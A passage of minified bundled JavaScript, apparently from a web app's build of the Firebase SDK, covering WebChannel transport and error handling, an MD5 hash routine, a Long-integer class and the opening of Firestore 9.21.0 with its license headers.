    de(t, "CI", e.M ? "0" : "1"),
    de(t, "AID", e.V),
    de(t, "TYPE", "xmlhttp"),
    fn(e, t),
    e.o && e.s && ps(t, e.o, e.s),
    e.K && e.g.setTimeout(e.K);
  var r = e.g;
  (e = e.oa), (r.L = 1), (r.v = go(xt(t))), (r.s = null), (r.S = !0), jl(r, e);
}
I.ib = function () {
  this.v != null && ((this.v = null), yo(this), ms(this), Oe(19));
};
function $n(e) {
  e.v != null && (B.clearTimeout(e.v), (e.v = null));
}
function ic(e, t) {
  var r = null;
  if (e.g == t) {
    $n(e), bs(e), (e.g = null);
    var n = 2;
  } else if (xi(e.h, t)) (r = t.F), Kl(e.h, t), (n = 1);
  else return;
  if (e.H != 0) {
    if (((e.ta = t.aa), t.i))
      if (n == 1) {
        (r = t.s ? t.s.length : 0), (t = Date.now() - t.G);
        var o = e.C;
        (n = ss()), Ae(n, new Nl(n, r)), vo(e);
      } else nc(e);
    else if (
      ((o = t.o),
      o == 3 ||
        (o == 0 && 0 < e.ta) ||
        !((n == 1 && Mu(e, t)) || (n == 2 && ms(e))))
    )
      switch ((r && 0 < r.length && ((t = e.h), (t.i = t.i.concat(r))), o)) {
        case 1:
          Wt(e, 5);
          break;
        case 4:
          Wt(e, 10);
          break;
        case 3:
          Wt(e, 6);
          break;
        default:
          Wt(e, 2);
      }
  }
}
function sc(e, t) {
  let r = e.ab + Math.floor(Math.random() * e.hb);
  return e.l || (r *= 2), r * t;
}
function Wt(e, t) {
  if ((e.j.info("Error code " + t), t == 2)) {
    var r = null;
    e.l && (r = null);
    var n = Me(e.pb, e);
    r ||
      ((r = new qt("//www.google.com/images/cleardot.gif")),
      (B.location && B.location.protocol == "http") || Fn(r, "https"),
      go(r)),
      Eu(r.toString(), n);
  } else Oe(2);
  (e.H = 0), e.l && e.l.za(t), ac(e), tc(e);
}
I.pb = function (e) {
  e
    ? (this.j.info("Successfully pinged google.com"), Oe(2))
    : (this.j.info("Failed to ping google.com"), Oe(1));
};
function ac(e) {
  if (((e.H = 0), (e.pa = []), e.l)) {
    const t = Zl(e.h);
    (t.length != 0 || e.i.length != 0) &&
      (g1(e.pa, t),
      g1(e.pa, e.i),
      (e.h.i.length = 0),
      Xi(e.i),
      (e.i.length = 0)),
      e.l.ya();
  }
}
function lc(e, t, r) {
  var n = r instanceof qt ? xt(r) : new qt(r, void 0);
  if (n.g != "") t && (n.g = t + "." + n.g), Hn(n, n.m);
  else {
    var o = B.location;
    (n = o.protocol),
      (t = t ? t + "." + o.hostname : o.hostname),
      (o = +o.port);
    var i = new qt(null, void 0);
    n && Fn(i, n), t && (i.g = t), o && Hn(i, o), r && (i.l = r), (n = i);
  }
  return (
    (r = e.F),
    (t = e.Da),
    r && t && de(n, r, t),
    de(n, "VER", e.qa),
    fn(e, n),
    n
  );
}
function cc(e, t, r) {
  if (t && !e.I)
    throw Error("Can't create secondary domain capable XhrIo object.");
  return (
    (t = r && e.Ha && !e.va ? new me(new mo({ ob: !0 })) : new me(e.va)),
    t.Oa(e.I),
    t
  );
}
function fc() {}
I = fc.prototype;
I.Ba = function () {};
I.Aa = function () {};
I.za = function () {};
I.ya = function () {};
I.Va = function () {};
function Je(e, t) {
  Ce.call(this),
    (this.g = new ec(t)),
    (this.l = e),
    (this.h = (t && t.messageUrlParams) || null),
    (e = (t && t.messageHeaders) || null),
    t &&
      t.clientProtocolHeaderRequired &&
      (e
        ? (e["X-Client-Protocol"] = "webchannel")
        : (e = { "X-Client-Protocol": "webchannel" })),
    (this.g.s = e),
    (e = (t && t.initMessageHeaders) || null),
    t &&
      t.messageContentType &&
      (e
        ? (e["X-WebChannel-Content-Type"] = t.messageContentType)
        : (e = { "X-WebChannel-Content-Type": t.messageContentType })),
    t &&
      t.Ca &&
      (e
        ? (e["X-WebChannel-Client-Profile"] = t.Ca)
        : (e = { "X-WebChannel-Client-Profile": t.Ca })),
    (this.g.U = e),
    (e = t && t.cc) && !Dn(e) && (this.g.o = e),
    (this.A = (t && t.supportsCrossDomainXhr) || !1),
    (this.v = (t && t.sendRawJson) || !1),
    (t = t && t.httpSessionIdParam) &&
      !Dn(t) &&
      ((this.g.F = t),
      (e = this.h),
      e !== null && t in e && ((e = this.h), t in e && delete e[t])),
    (this.j = new Cr(this));
}
_e(Je, Ce);
Je.prototype.m = function () {
  (this.g.l = this.j), this.A && (this.g.I = !0);
  var e = this.g,
    t = this.l,
    r = this.h || void 0;
  Oe(0),
    (e.Y = t),
    (e.ma = r || {}),
    (e.M = e.aa),
    (e.G = lc(e, null, e.Y)),
    vo(e);
};
Je.prototype.close = function () {
  gs(this.g);
};
Je.prototype.u = function (e) {
  var t = this.g;
  if (typeof e == "string") {
    var r = {};
    (r.__data__ = e), (e = r);
  } else this.v && ((r = {}), (r.__data__ = ns(e)), (e = r));
  t.i.push(new Cu(t.fb++, e)), t.H == 3 && vo(t);
};
Je.prototype.N = function () {
  (this.g.l = null),
    delete this.j,
    gs(this.g),
    delete this.g,
    Je.$.N.call(this);
};
function hc(e) {
  cs.call(this);
  var t = e.__sm__;
  if (t) {
    e: {
      for (const r in t) {
        e = r;
        break e;
      }
      e = void 0;
    }
    (this.i = e) && ((e = this.i), (t = t !== null && e in t ? t[e] : void 0)),
      (this.data = t);
  } else this.data = e;
}
_e(hc, cs);
function uc() {
  fs.call(this), (this.status = 1);
}
_e(uc, fs);
function Cr(e) {
  this.g = e;
}
_e(Cr, fc);
Cr.prototype.Ba = function () {
  Ae(this.g, "a");
};
Cr.prototype.Aa = function (e) {
  Ae(this.g, new hc(e));
};
Cr.prototype.za = function (e) {
  Ae(this.g, new uc());
};
Cr.prototype.ya = function () {
  Ae(this.g, "b");
};
function Nu() {
  this.blockSize = -1;
}
function gt() {
  (this.blockSize = -1),
    (this.blockSize = 64),
    (this.g = Array(4)),
    (this.m = Array(this.blockSize)),
    (this.i = this.h = 0),
    this.reset();
}
_e(gt, Nu);
gt.prototype.reset = function () {
  (this.g[0] = 1732584193),
    (this.g[1] = 4023233417),
    (this.g[2] = 2562383102),
    (this.g[3] = 271733878),
    (this.i = this.h = 0);
};
function Fo(e, t, r) {
  r || (r = 0);
  var n = Array(16);
  if (typeof t == "string")
    for (var o = 0; 16 > o; ++o)
      n[o] =
        t.charCodeAt(r++) |
        (t.charCodeAt(r++) << 8) |
        (t.charCodeAt(r++) << 16) |
        (t.charCodeAt(r++) << 24);
  else
    for (o = 0; 16 > o; ++o)
      n[o] = t[r++] | (t[r++] << 8) | (t[r++] << 16) | (t[r++] << 24);
  (t = e.g[0]), (r = e.g[1]), (o = e.g[2]);
  var i = e.g[3],
    a = (t + (i ^ (r & (o ^ i))) + n[0] + 3614090360) & 4294967295;
  (t = r + (((a << 7) & 4294967295) | (a >>> 25))),
    (a = (i + (o ^ (t & (r ^ o))) + n[1] + 3905402710) & 4294967295),
    (i = t + (((a << 12) & 4294967295) | (a >>> 20))),
    (a = (o + (r ^ (i & (t ^ r))) + n[2] + 606105819) & 4294967295),
    (o = i + (((a << 17) & 4294967295) | (a >>> 15))),
    (a = (r + (t ^ (o & (i ^ t))) + n[3] + 3250441966) & 4294967295),
    (r = o + (((a << 22) & 4294967295) | (a >>> 10))),
    (a = (t + (i ^ (r & (o ^ i))) + n[4] + 4118548399) & 4294967295),
    (t = r + (((a << 7) & 4294967295) | (a >>> 25))),
    (a = (i + (o ^ (t & (r ^ o))) + n[5] + 1200080426) & 4294967295),
    (i = t + (((a << 12) & 4294967295) | (a >>> 20))),
    (a = (o + (r ^ (i & (t ^ r))) + n[6] + 2821735955) & 4294967295),
    (o = i + (((a << 17) & 4294967295) | (a >>> 15))),
    (a = (r + (t ^ (o & (i ^ t))) + n[7] + 4249261313) & 4294967295),
    (r = o + (((a << 22) & 4294967295) | (a >>> 10))),
    (a = (t + (i ^ (r & (o ^ i))) + n[8] + 1770035416) & 4294967295),
    (t = r + (((a << 7) & 4294967295) | (a >>> 25))),
    (a = (i + (o ^ (t & (r ^ o))) + n[9] + 2336552879) & 4294967295),
    (i = t + (((a << 12) & 4294967295) | (a >>> 20))),
    (a = (o + (r ^ (i & (t ^ r))) + n[10] + 4294925233) & 4294967295),
    (o = i + (((a << 17) & 4294967295) | (a >>> 15))),
    (a = (r + (t ^ (o & (i ^ t))) + n[11] + 2304563134) & 4294967295),
    (r = o + (((a << 22) & 4294967295) | (a >>> 10))),
    (a = (t + (i ^ (r & (o ^ i))) + n[12] + 1804603682) & 4294967295),
    (t = r + (((a << 7) & 4294967295) | (a >>> 25))),
    (a = (i + (o ^ (t & (r ^ o))) + n[13] + 4254626195) & 4294967295),
    (i = t + (((a << 12) & 4294967295) | (a >>> 20))),
    (a = (o + (r ^ (i & (t ^ r))) + n[14] + 2792965006) & 4294967295),
    (o = i + (((a << 17) & 4294967295) | (a >>> 15))),
    (a = (r + (t ^ (o & (i ^ t))) + n[15] + 1236535329) & 4294967295),
    (r = o + (((a << 22) & 4294967295) | (a >>> 10))),
    (a = (t + (o ^ (i & (r ^ o))) + n[1] + 4129170786) & 4294967295),
    (t = r + (((a << 5) & 4294967295) | (a >>> 27))),
    (a = (i + (r ^ (o & (t ^ r))) + n[6] + 3225465664) & 4294967295),
    (i = t + (((a << 9) & 4294967295) | (a >>> 23))),
    (a = (o + (t ^ (r & (i ^ t))) + n[11] + 643717713) & 4294967295),
    (o = i + (((a << 14) & 4294967295) | (a >>> 18))),
    (a = (r + (i ^ (t & (o ^ i))) + n[0] + 3921069994) & 4294967295),
    (r = o + (((a << 20) & 4294967295) | (a >>> 12))),
    (a = (t + (o ^ (i & (r ^ o))) + n[5] + 3593408605) & 4294967295),
    (t = r + (((a << 5) & 4294967295) | (a >>> 27))),
    (a = (i + (r ^ (o & (t ^ r))) + n[10] + 38016083) & 4294967295),
    (i = t + (((a << 9) & 4294967295) | (a >>> 23))),
    (a = (o + (t ^ (r & (i ^ t))) + n[15] + 3634488961) & 4294967295),
    (o = i + (((a << 14) & 4294967295) | (a >>> 18))),
    (a = (r + (i ^ (t & (o ^ i))) + n[4] + 3889429448) & 4294967295),
    (r = o + (((a << 20) & 4294967295) | (a >>> 12))),
    (a = (t + (o ^ (i & (r ^ o))) + n[9] + 568446438) & 4294967295),
    (t = r + (((a << 5) & 4294967295) | (a >>> 27))),
    (a = (i + (r ^ (o & (t ^ r))) + n[14] + 3275163606) & 4294967295),
    (i = t + (((a << 9) & 4294967295) | (a >>> 23))),
    (a = (o + (t ^ (r & (i ^ t))) + n[3] + 4107603335) & 4294967295),
    (o = i + (((a << 14) & 4294967295) | (a >>> 18))),
    (a = (r + (i ^ (t & (o ^ i))) + n[8] + 1163531501) & 4294967295),
    (r = o + (((a << 20) & 4294967295) | (a >>> 12))),
    (a = (t + (o ^ (i & (r ^ o))) + n[13] + 2850285829) & 4294967295),
    (t = r + (((a << 5) & 4294967295) | (a >>> 27))),
    (a = (i + (r ^ (o & (t ^ r))) + n[2] + 4243563512) & 4294967295),
    (i = t + (((a << 9) & 4294967295) | (a >>> 23))),
    (a = (o + (t ^ (r & (i ^ t))) + n[7] + 1735328473) & 4294967295),
    (o = i + (((a << 14) & 4294967295) | (a >>> 18))),
    (a = (r + (i ^ (t & (o ^ i))) + n[12] + 2368359562) & 4294967295),
    (r = o + (((a << 20) & 4294967295) | (a >>> 12))),
    (a = (t + (r ^ o ^ i) + n[5] + 4294588738) & 4294967295),
    (t = r + (((a << 4) & 4294967295) | (a >>> 28))),
    (a = (i + (t ^ r ^ o) + n[8] + 2272392833) & 4294967295),
    (i = t + (((a << 11) & 4294967295) | (a >>> 21))),
    (a = (o + (i ^ t ^ r) + n[11] + 1839030562) & 4294967295),
    (o = i + (((a << 16) & 4294967295) | (a >>> 16))),
    (a = (r + (o ^ i ^ t) + n[14] + 4259657740) & 4294967295),
    (r = o + (((a << 23) & 4294967295) | (a >>> 9))),
    (a = (t + (r ^ o ^ i) + n[1] + 2763975236) & 4294967295),
    (t = r + (((a << 4) & 4294967295) | (a >>> 28))),
    (a = (i + (t ^ r ^ o) + n[4] + 1272893353) & 4294967295),
    (i = t + (((a << 11) & 4294967295) | (a >>> 21))),
    (a = (o + (i ^ t ^ r) + n[7] + 4139469664) & 4294967295),
    (o = i + (((a << 16) & 4294967295) | (a >>> 16))),
    (a = (r + (o ^ i ^ t) + n[10] + 3200236656) & 4294967295),
    (r = o + (((a << 23) & 4294967295) | (a >>> 9))),
    (a = (t + (r ^ o ^ i) + n[13] + 681279174) & 4294967295),
    (t = r + (((a << 4) & 4294967295) | (a >>> 28))),
    (a = (i + (t ^ r ^ o) + n[0] + 3936430074) & 4294967295),
    (i = t + (((a << 11) & 4294967295) | (a >>> 21))),
    (a = (o + (i ^ t ^ r) + n[3] + 3572445317) & 4294967295),
    (o = i + (((a << 16) & 4294967295) | (a >>> 16))),
    (a = (r + (o ^ i ^ t) + n[6] + 76029189) & 4294967295),
    (r = o + (((a << 23) & 4294967295) | (a >>> 9))),
    (a = (t + (r ^ o ^ i) + n[9] + 3654602809) & 4294967295),
    (t = r + (((a << 4) & 4294967295) | (a >>> 28))),
    (a = (i + (t ^ r ^ o) + n[12] + 3873151461) & 4294967295),
    (i = t + (((a << 11) & 4294967295) | (a >>> 21))),
    (a = (o + (i ^ t ^ r) + n[15] + 530742520) & 4294967295),
    (o = i + (((a << 16) & 4294967295) | (a >>> 16))),
    (a = (r + (o ^ i ^ t) + n[2] + 3299628645) & 4294967295),
    (r = o + (((a << 23) & 4294967295) | (a >>> 9))),
    (a = (t + (o ^ (r | ~i)) + n[0] + 4096336452) & 4294967295),
    (t = r + (((a << 6) & 4294967295) | (a >>> 26))),
    (a = (i + (r ^ (t | ~o)) + n[7] + 1126891415) & 4294967295),
    (i = t + (((a << 10) & 4294967295) | (a >>> 22))),
    (a = (o + (t ^ (i | ~r)) + n[14] + 2878612391) & 4294967295),
    (o = i + (((a << 15) & 4294967295) | (a >>> 17))),
    (a = (r + (i ^ (o | ~t)) + n[5] + 4237533241) & 4294967295),
    (r = o + (((a << 21) & 4294967295) | (a >>> 11))),
    (a = (t + (o ^ (r | ~i)) + n[12] + 1700485571) & 4294967295),
    (t = r + (((a << 6) & 4294967295) | (a >>> 26))),
    (a = (i + (r ^ (t | ~o)) + n[3] + 2399980690) & 4294967295),
    (i = t + (((a << 10) & 4294967295) | (a >>> 22))),
    (a = (o + (t ^ (i | ~r)) + n[10] + 4293915773) & 4294967295),
    (o = i + (((a << 15) & 4294967295) | (a >>> 17))),
    (a = (r + (i ^ (o | ~t)) + n[1] + 2240044497) & 4294967295),
    (r = o + (((a << 21) & 4294967295) | (a >>> 11))),
    (a = (t + (o ^ (r | ~i)) + n[8] + 1873313359) & 4294967295),
    (t = r + (((a << 6) & 4294967295) | (a >>> 26))),
    (a = (i + (r ^ (t | ~o)) + n[15] + 4264355552) & 4294967295),
    (i = t + (((a << 10) & 4294967295) | (a >>> 22))),
    (a = (o + (t ^ (i | ~r)) + n[6] + 2734768916) & 4294967295),
    (o = i + (((a << 15) & 4294967295) | (a >>> 17))),
    (a = (r + (i ^ (o | ~t)) + n[13] + 1309151649) & 4294967295),
    (r = o + (((a << 21) & 4294967295) | (a >>> 11))),
    (a = (t + (o ^ (r | ~i)) + n[4] + 4149444226) & 4294967295),
    (t = r + (((a << 6) & 4294967295) | (a >>> 26))),
    (a = (i + (r ^ (t | ~o)) + n[11] + 3174756917) & 4294967295),
    (i = t + (((a << 10) & 4294967295) | (a >>> 22))),
    (a = (o + (t ^ (i | ~r)) + n[2] + 718787259) & 4294967295),
    (o = i + (((a << 15) & 4294967295) | (a >>> 17))),
    (a = (r + (i ^ (o | ~t)) + n[9] + 3951481745) & 4294967295),
    (e.g[0] = (e.g[0] + t) & 4294967295),
    (e.g[1] =
      (e.g[1] + (o + (((a << 21) & 4294967295) | (a >>> 11)))) & 4294967295),
    (e.g[2] = (e.g[2] + o) & 4294967295),
    (e.g[3] = (e.g[3] + i) & 4294967295);
}
gt.prototype.j = function (e, t) {
  t === void 0 && (t = e.length);
  for (var r = t - this.blockSize, n = this.m, o = this.h, i = 0; i < t; ) {
    if (o == 0) for (; i <= r; ) Fo(this, e, i), (i += this.blockSize);
    if (typeof e == "string") {
      for (; i < t; )
        if (((n[o++] = e.charCodeAt(i++)), o == this.blockSize)) {
          Fo(this, n), (o = 0);
          break;
        }
    } else
      for (; i < t; )
        if (((n[o++] = e[i++]), o == this.blockSize)) {
          Fo(this, n), (o = 0);
          break;
        }
  }
  (this.h = o), (this.i += t);
};
gt.prototype.l = function () {
  var e = Array((56 > this.h ? this.blockSize : 2 * this.blockSize) - this.h);
  e[0] = 128;
  for (var t = 1; t < e.length - 8; ++t) e[t] = 0;
  var r = 8 * this.i;
  for (t = e.length - 8; t < e.length; ++t) (e[t] = r & 255), (r /= 256);
  for (this.j(e), e = Array(16), t = r = 0; 4 > t; ++t)
    for (var n = 0; 32 > n; n += 8) e[r++] = (this.g[t] >>> n) & 255;
  return e;
};
function Q(e, t) {
  this.h = t;
  for (var r = [], n = !0, o = e.length - 1; 0 <= o; o--) {
    var i = e[o] | 0;
    (n && i == t) || ((r[o] = i), (n = !1));
  }
  this.g = r;
}
var Ru = {};
function ws(e) {
  return -128 <= e && 128 > e
    ? dl(Ru, e, function (t) {
        return new Q([t | 0], 0 > t ? -1 : 0);
      })
    : new Q([e | 0], 0 > e ? -1 : 0);
}
function ht(e) {
  if (isNaN(e) || !isFinite(e)) return hr;
  if (0 > e) return Ee(ht(-e));
  for (var t = [], r = 1, n = 0; e >= r; n++) (t[n] = (e / r) | 0), (r *= Ci);
  return new Q(t, 0);
}
function dc(e, t) {
  if (e.length == 0) throw Error("number format error: empty string");
  if (((t = t || 10), 2 > t || 36 < t)) throw Error("radix out of range: " + t);
  if (e.charAt(0) == "-") return Ee(dc(e.substring(1), t));
  if (0 <= e.indexOf("-"))
    throw Error('number format error: interior "-" character');
  for (var r = ht(Math.pow(t, 8)), n = hr, o = 0; o < e.length; o += 8) {
    var i = Math.min(8, e.length - o),
      a = parseInt(e.substring(o, o + i), t);
    8 > i
      ? ((i = ht(Math.pow(t, i))), (n = n.R(i).add(ht(a))))
      : ((n = n.R(r)), (n = n.add(ht(a))));
  }
  return n;
}
var Ci = 4294967296,
  hr = ws(0),
  _i = ws(1),
  E1 = ws(16777216);
I = Q.prototype;
I.ea = function () {
  if (Ge(this)) return -Ee(this).ea();
  for (var e = 0, t = 1, r = 0; r < this.g.length; r++) {
    var n = this.D(r);
    (e += (0 <= n ? n : Ci + n) * t), (t *= Ci);
  }
  return e;
};
I.toString = function (e) {
  if (((e = e || 10), 2 > e || 36 < e)) throw Error("radix out of range: " + e);
  if (yt(this)) return "0";
  if (Ge(this)) return "-" + Ee(this).toString(e);
  for (var t = ht(Math.pow(e, 6)), r = this, n = ""; ; ) {
    var o = Un(r, t).g;
    r = zn(r, o.R(t));
    var i = ((0 < r.g.length ? r.g[0] : r.h) >>> 0).toString(e);
    if (((r = o), yt(r))) return i + n;
    for (; 6 > i.length; ) i = "0" + i;
    n = i + n;
  }
};
I.D = function (e) {
  return 0 > e ? 0 : e < this.g.length ? this.g[e] : this.h;
};
function yt(e) {
  if (e.h != 0) return !1;
  for (var t = 0; t < e.g.length; t++) if (e.g[t] != 0) return !1;
  return !0;
}
function Ge(e) {
  return e.h == -1;
}
I.X = function (e) {
  return (e = zn(this, e)), Ge(e) ? -1 : yt(e) ? 0 : 1;
};
function Ee(e) {
  for (var t = e.g.length, r = [], n = 0; n < t; n++) r[n] = ~e.g[n];
  return new Q(r, ~e.h).add(_i);
}
I.abs = function () {
  return Ge(this) ? Ee(this) : this;
};
I.add = function (e) {
  for (
    var t = Math.max(this.g.length, e.g.length), r = [], n = 0, o = 0;
    o <= t;
    o++
  ) {
    var i = n + (this.D(o) & 65535) + (e.D(o) & 65535),
      a = (i >>> 16) + (this.D(o) >>> 16) + (e.D(o) >>> 16);
    (n = a >>> 16), (i &= 65535), (a &= 65535), (r[o] = (a << 16) | i);
  }
  return new Q(r, r[r.length - 1] & -2147483648 ? -1 : 0);
};
function zn(e, t) {
  return e.add(Ee(t));
}
I.R = function (e) {
  if (yt(this) || yt(e)) return hr;
  if (Ge(this)) return Ge(e) ? Ee(this).R(Ee(e)) : Ee(Ee(this).R(e));
  if (Ge(e)) return Ee(this.R(Ee(e)));
  if (0 > this.X(E1) && 0 > e.X(E1)) return ht(this.ea() * e.ea());
  for (var t = this.g.length + e.g.length, r = [], n = 0; n < 2 * t; n++)
    r[n] = 0;
  for (n = 0; n < this.g.length; n++)
    for (var o = 0; o < e.g.length; o++) {
      var i = this.D(n) >>> 16,
        a = this.D(n) & 65535,
        l = e.D(o) >>> 16,
        c = e.D(o) & 65535;
      (r[2 * n + 2 * o] += a * c),
        xn(r, 2 * n + 2 * o),
        (r[2 * n + 2 * o + 1] += i * c),
        xn(r, 2 * n + 2 * o + 1),
        (r[2 * n + 2 * o + 1] += a * l),
        xn(r, 2 * n + 2 * o + 1),
        (r[2 * n + 2 * o + 2] += i * l),
        xn(r, 2 * n + 2 * o + 2);
    }
  for (n = 0; n < t; n++) r[n] = (r[2 * n + 1] << 16) | r[2 * n];
  for (n = t; n < 2 * t; n++) r[n] = 0;
  return new Q(r, 0);
};
function xn(e, t) {
  for (; (e[t] & 65535) != e[t]; )
    (e[t + 1] += e[t] >>> 16), (e[t] &= 65535), t++;
}
function Ar(e, t) {
  (this.g = e), (this.h = t);
}
function Un(e, t) {
  if (yt(t)) throw Error("division by zero");
  if (yt(e)) return new Ar(hr, hr);
  if (Ge(e)) return (t = Un(Ee(e), t)), new Ar(Ee(t.g), Ee(t.h));
  if (Ge(t)) return (t = Un(e, Ee(t))), new Ar(Ee(t.g), t.h);
  if (30 < e.g.length) {
    if (Ge(e) || Ge(t))
      throw Error("slowDivide_ only works with positive integers.");
    for (var r = _i, n = t; 0 >= n.X(e); ) (r = A1(r)), (n = A1(n));
    var o = er(r, 1),
      i = er(n, 1);
    for (n = er(n, 2), r = er(r, 2); !yt(n); ) {
      var a = i.add(n);
      0 >= a.X(e) && ((o = o.add(r)), (i = a)), (n = er(n, 1)), (r = er(r, 1));
    }
    return (t = zn(e, o.R(t))), new Ar(o, t);
  }
  for (o = hr; 0 <= e.X(t); ) {
    for (
      r = Math.max(1, Math.floor(e.ea() / t.ea())),
        n = Math.ceil(Math.log(r) / Math.LN2),
        n = 48 >= n ? 1 : Math.pow(2, n - 48),
        i = ht(r),
        a = i.R(t);
      Ge(a) || 0 < a.X(e);

    )
      (r -= n), (i = ht(r)), (a = i.R(t));
    yt(i) && (i = _i), (o = o.add(i)), (e = zn(e, a));
  }
  return new Ar(o, e);
}
I.gb = function (e) {
  return Un(this, e).h;
};
I.and = function (e) {
  for (var t = Math.max(this.g.length, e.g.length), r = [], n = 0; n < t; n++)
    r[n] = this.D(n) & e.D(n);
  return new Q(r, this.h & e.h);
};
I.or = function (e) {
  for (var t = Math.max(this.g.length, e.g.length), r = [], n = 0; n < t; n++)
    r[n] = this.D(n) | e.D(n);
  return new Q(r, this.h | e.h);
};
I.xor = function (e) {
  for (var t = Math.max(this.g.length, e.g.length), r = [], n = 0; n < t; n++)
    r[n] = this.D(n) ^ e.D(n);
  return new Q(r, this.h ^ e.h);
};
function A1(e) {
  for (var t = e.g.length + 1, r = [], n = 0; n < t; n++)
    r[n] = (e.D(n) << 1) | (e.D(n - 1) >>> 31);
  return new Q(r, e.h);
}
function er(e, t) {
  var r = t >> 5;
  t %= 32;
  for (var n = e.g.length - r, o = [], i = 0; i < n; i++)
    o[i] =
      0 < t ? (e.D(i + r) >>> t) | (e.D(i + r + 1) << (32 - t)) : e.D(i + r);
  return new Q(o, e.h);
}
Je.prototype.send = Je.prototype.u;
Je.prototype.open = Je.prototype.m;
Je.prototype.close = Je.prototype.close;
as.NO_ERROR = 0;
as.TIMEOUT = 8;
as.HTTP_ERROR = 6;
fu.COMPLETE = "complete";
ho.OPEN = "a";
ho.CLOSE = "b";
ho.ERROR = "c";
ho.MESSAGE = "d";
Ce.prototype.listen = Ce.prototype.O;
me.prototype.listenOnce = me.prototype.P;
me.prototype.getLastError = me.prototype.Sa;
me.prototype.getLastErrorCode = me.prototype.Ia;
me.prototype.getStatus = me.prototype.da;
me.prototype.getResponseJson = me.prototype.Wa;
me.prototype.getResponseText = me.prototype.ja;
me.prototype.send = me.prototype.ha;
me.prototype.setWithCredentials = me.prototype.Oa;
gt.prototype.digest = gt.prototype.l;
gt.prototype.reset = gt.prototype.reset;
gt.prototype.update = gt.prototype.j;
Q.prototype.add = Q.prototype.add;
Q.prototype.multiply = Q.prototype.R;
Q.prototype.modulo = Q.prototype.gb;
Q.prototype.compare = Q.prototype.X;
Q.prototype.toNumber = Q.prototype.ea;
Q.prototype.toString = Q.prototype.toString;
Q.prototype.getBits = Q.prototype.D;
Q.fromNumber = ht;
Q.fromString = dc;
var ju = Q;
const I1 = "@firebase/firestore";
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Be {
  constructor(t) {
    this.uid = t;
  }
  isAuthenticated() {
    return this.uid != null;
  }
  toKey() {
    return this.isAuthenticated() ? "uid:" + this.uid : "anonymous-user";
  }
  isEqual(t) {
    return t.uid === this.uid;
  }
}
(Be.UNAUTHENTICATED = new Be(null)),
  (Be.GOOGLE_CREDENTIALS = new Be("google-credentials-uid")),
  (Be.FIRST_PARTY = new Be("first-party-uid")),
  (Be.MOCK_USER = new Be("mock-user"));
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ let xo = "9.21.0";
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const Vn = new al("@firebase/firestore");
function Ve(e, ...t) {
  if (Vn.logLevel <= se.DEBUG) {
    const r = t.map(pc);
    Vn.debug(`Firestore (${xo}): ${e}`, ...r);
  }
}
function ys(e, ...t) {
  if (Vn.logLevel <= se.ERROR) {
    const r = t.map(pc);
    Vn.error(`Firestore (${xo}): ${e}`, ...r);
  }
}
function pc(e) {
  if (typeof e == "string") return e;
  try {
    return (t = e), JSON.stringify(t);
  } catch {
    return e;
  }
  /**
   * @license
   * Copyright 2020 Google LLC
   *
   * Licensed under the Apache License, Version 2.0 (the "License");
   * you may not use this file except in compliance with the License.
   * You may obtain a copy of the License at
   *
   *   http://www.apache.org/licenses/LICENSE-2.0
   *
   * Unless required by applicable law or agreed to in writing, software
   * distributed under the License is distributed on an "AS IS" BASIS,
   * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
   * See the License for the specific language governing permissions and
   * limitations under the License.
   */ var t;
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ function gc(e = "Unexpected state") {
  const t = `FIRESTORE (${xo}) INTERNAL ASSERTION FAILED: ` + e;
  throw (ys(t), new Error(t));
}
function Li(e, t) {
  e || gc();
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const ut = {
  OK: "ok",
  CANCELLED: "cancelled",
  UNKNOWN: "unknown",
  INVALID_ARGUMENT: "invalid-argument",
  DEADLINE_EXCEEDED: "deadline-exceeded",
  NOT_FOUND: "not-found",
  ALREADY_EXISTS: "already-exists",
  PERMISSION_DENIED: "permission-denied",
  UNAUTHENTICATED: "unauthenticated",
  RESOURCE_EXHAUSTED: "resource-exhausted",
  FAILED_PRECONDITION: "failed-precondition",
  ABORTED: "aborted",
  OUT_OF_RANGE: "out-of-range",
  UNIMPLEMENTED: "unimplemented",
  INTERNAL: "internal",
  UNAVAILABLE: "unavailable",
  DATA_LOSS: "data-loss",
};
class dt extends yr {
  constructor(t, r) {
    super(t, r),
      (this.code = t),
      (this.message = r),
      (this.toString = () =>
        `${this.name}: [code=${this.code}]: ${this.message}`);
  }
